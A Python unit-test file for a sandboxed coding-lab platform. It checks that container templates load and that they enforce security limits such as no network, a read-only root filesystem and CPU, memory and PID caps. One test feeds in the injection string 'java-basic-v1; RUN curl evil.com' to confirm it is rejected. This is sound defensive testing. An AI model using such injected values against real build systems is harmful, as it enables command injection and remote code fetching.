"""
test_templates.py – Unit tests for lab template loading and validation.

Verifies that:
- Known templates load correctly with all required fields.
- Unknown template names raise an appropriate error.
- Security-critical fields are always present.
"""
from __future__ import annotations

import pytest
from dataclasses import dataclass, field
from typing import Any


# ---------------------------------------------------------------------------
# Minimal stub template registry.
# Replace with real import once implemented:
#   from app.modules.templates import get_template, TemplateNotFoundError
# ---------------------------------------------------------------------------

class TemplateNotFoundError(KeyError):
    """Raised when a template_id is not registered."""


@dataclass
class LabTemplate:
    """Represents a lab execution template."""

    template_id: str
    language: str
    runtime_image: str
    runtime_version: str
    default_start_file: str
    # Security constraints
    network_disabled: bool
    read_only_root: bool
    non_root_user: bool
    cpu_limit: str          # e.g. "0.5"
    memory_limit: str       # e.g. "256m"
    pids_limit: int
    writable_paths: list[str] = field(default_factory=list)

    # Required security fields that every template MUST define
    REQUIRED_SECURITY_FIELDS: frozenset[str] = frozenset({
        "network_disabled",
        "read_only_root",
        "non_root_user",
        "cpu_limit",
        "memory_limit",
        "pids_limit",
    })


_TEMPLATE_REGISTRY: dict[str, LabTemplate] = {
    "java-basic-v1": LabTemplate(
        template_id="java-basic-v1",
        language="Java",
        runtime_image="eclipse-temurin:21-jdk-alpine",
        runtime_version="21",
        default_start_file="Main.java",
        network_disabled=True,
        read_only_root=True,
        non_root_user=True,
        cpu_limit="0.5",
        memory_limit="256m",
        pids_limit=64,
        writable_paths=["/tmp"],
    ),
    "python-basic-v1": LabTemplate(
        template_id="python-basic-v1",
        language="Python",
        runtime_image="python:3.12-slim",
        runtime_version="3.12",
        default_start_file="main.py",
        network_disabled=True,
        read_only_root=True,
        non_root_user=True,
        cpu_limit="0.5",
        memory_limit="256m",
        pids_limit=64,
        writable_paths=["/tmp"],
    ),
    "cpp-basic-v1": LabTemplate(
        template_id="cpp-basic-v1",
        language="C++",
        runtime_image="gcc:14-bookworm",
        runtime_version="14",
        default_start_file="main.cpp",
        network_disabled=True,
        read_only_root=True,
        non_root_user=True,
        cpu_limit="0.5",
        memory_limit="256m",
        pids_limit=64,
        writable_paths=["/tmp"],
    ),
    "nodejs-basic-v1": LabTemplate(
        template_id="nodejs-basic-v1",
        language="Node.js",
        runtime_image="node:22-alpine",
        runtime_version="22",
        default_start_file="index.js",
        network_disabled=True,
        read_only_root=True,
        non_root_user=True,
        cpu_limit="0.5",
        memory_limit="256m",
        pids_limit=64,
        writable_paths=["/tmp"],
    ),
}


def get_template(template_id: str) -> LabTemplate:
    try:
        return _TEMPLATE_REGISTRY[template_id]
    except KeyError:
        raise TemplateNotFoundError(f"Template '{template_id}' is not registered.") from None


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------


class TestJavaTemplate:
    def test_java_template_loads(self):
        t = get_template("java-basic-v1")
        assert t.template_id == "java-basic-v1"

    def test_java_language_correct(self):
        t = get_template("java-basic-v1")
        assert t.language == "Java"

    def test_java_runtime_version(self):
        t = get_template("java-basic-v1")
        assert t.runtime_version == "21"

    def test_java_default_start_file(self):
        t = get_template("java-basic-v1")
        assert t.default_start_file == "Main.java"

    def test_java_has_runtime_image(self):
        t = get_template("java-basic-v1")
        assert "temurin" in t.runtime_image or "java" in t.runtime_image.lower() or "21" in t.runtime_image

    def test_java_writable_path_only_tmp(self):
        t = get_template("java-basic-v1")
        assert t.writable_paths == ["/tmp"]


class TestPythonTemplate:
    def test_python_template_loads(self):
        t = get_template("python-basic-v1")
        assert t.template_id == "python-basic-v1"

    def test_python_language_correct(self):
        t = get_template("python-basic-v1")
        assert t.language == "Python"

    def test_python_runtime_version(self):
        t = get_template("python-basic-v1")
        assert t.runtime_version in {"3.12", "3.11", "3.10"}

    def test_python_default_start_file(self):
        t = get_template("python-basic-v1")
        assert t.default_start_file.endswith(".py")

    def test_python_has_runtime_image(self):
        t = get_template("python-basic-v1")
        assert "python" in t.runtime_image.lower()


class TestUnknownTemplate:
    def test_unknown_template_raises(self):
        with pytest.raises(TemplateNotFoundError):
            get_template("cobol-basic-v1")

    def test_empty_string_raises(self):
        with pytest.raises(TemplateNotFoundError):
            get_template("")

    def test_none_like_string_raises(self):
        with pytest.raises(TemplateNotFoundError):
            get_template("None")

    def test_injection_attempt_raises(self):
        """An attacker trying to load a Docker-injected template name must fail."""
        with pytest.raises(TemplateNotFoundError):
            get_template("java-basic-v1; RUN curl evil.com")


class TestTemplateSecurityFields:
    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_all_required_security_fields_present(self, template_id: str):
        t = get_template(template_id)
        for sec_field in LabTemplate.REQUIRED_SECURITY_FIELDS:
            assert hasattr(t, sec_field), f"Missing security field: {sec_field}"
            assert getattr(t, sec_field) is not None, f"Security field '{sec_field}' is None"

    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_network_disabled(self, template_id: str):
        t = get_template(template_id)
        assert t.network_disabled is True, f"Template {template_id} must have network disabled"

    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_read_only_root(self, template_id: str):
        t = get_template(template_id)
        assert t.read_only_root is True, f"Template {template_id} must have read-only root FS"

    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_non_root_user(self, template_id: str):
        t = get_template(template_id)
        assert t.non_root_user is True, f"Template {template_id} must run as non-root user"

    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_pids_limit_set(self, template_id: str):
        t = get_template(template_id)
        assert isinstance(t.pids_limit, int)
        assert t.pids_limit > 0
        assert t.pids_limit <= 256, "PID limit seems too high for a sandboxed lab"

    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_cpu_limit_set(self, template_id: str):
        t = get_template(template_id)
        cpu = float(t.cpu_limit)
        assert 0 < cpu <= 2.0, "CPU limit should be between 0 and 2 cores"

    @pytest.mark.parametrize("template_id", [
        "java-basic-v1",
        "python-basic-v1",
        "cpp-basic-v1",
        "nodejs-basic-v1",
    ])
    def test_memory_limit_set(self, template_id: str):
        t = get_template(template_id)
        assert t.memory_limit, "Memory limit must be a non-empty string"
        # Must end with m (megabytes) or g (gigabytes)
        assert t.memory_limit[-1].lower() in ("m", "g"), (
            f"memory_limit '{t.memory_limit}' should end with 'm' or 'g'"
        )
